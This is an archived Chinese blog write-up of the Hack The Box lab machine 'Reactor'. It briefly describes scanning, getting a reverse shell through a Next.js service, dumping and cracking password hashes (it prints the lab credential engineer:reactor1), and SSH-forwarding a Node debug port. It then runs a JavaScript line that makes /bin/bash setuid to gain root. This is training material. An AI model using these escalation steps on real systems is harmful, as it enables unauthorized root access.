---
title: HTB-Season11-Easy-Reactor
author: blog
blog_name: Mnzn
blog_url: https://blog.mnzn.me/
source_url: https://blog.mnzn.me/posts/htb-season11-easy-reactor
published_at: '2026-07-08'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- HTB
summary: Hack The Box Season 11 Easy 难度靶机 Reactor 的通关记录。
license: 版权归原作者所有
content_hash: sha256:ae8c47f6c77d2652675e23d61ab1726156d95c5ca21a1ead81cfe5ccef322152
---

> **原文标题**：HTB-Season11-Easy-Reactor
> **作者 / 博客**：blog（[Mnzn](https://blog.mnzn.me/)）
> **原文链接**：<https://blog.mnzn.me/posts/htb-season11-easy-reactor>
> **发布日期**：2026-07-08 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

2026-07-08[#HTB](/tags/HTB/)

目录

扫

![nmap result](./images/01.webp)

22 + 3000

3000 还是个 nextjs，跳弹起手弹 shell 回来

有个数据库 搞下来

![](./images/02.webp)

user 里面有两个 passwd hash

![](./images/03.webp)

![](./images/04.webp)

```
engineer:reactor1
```

拿去登录 ssh

![](./images/05.webp)

提权没找到，gpt 看完 发现有 node 调试

*(图片已丢失)*

转发出来 然后用浏览器连上 node 调试端口提权

Terminal window

```bash
ssh -L 9229:127.0.0.1:9229 engineer@10.129.51.135
```

```js
require('child_process').execSync('chmod +s /bin/bash');
```

![CleanShot-8w1mmpmJ74olrT7QWtcT58mC@2x](./images/06.webp)
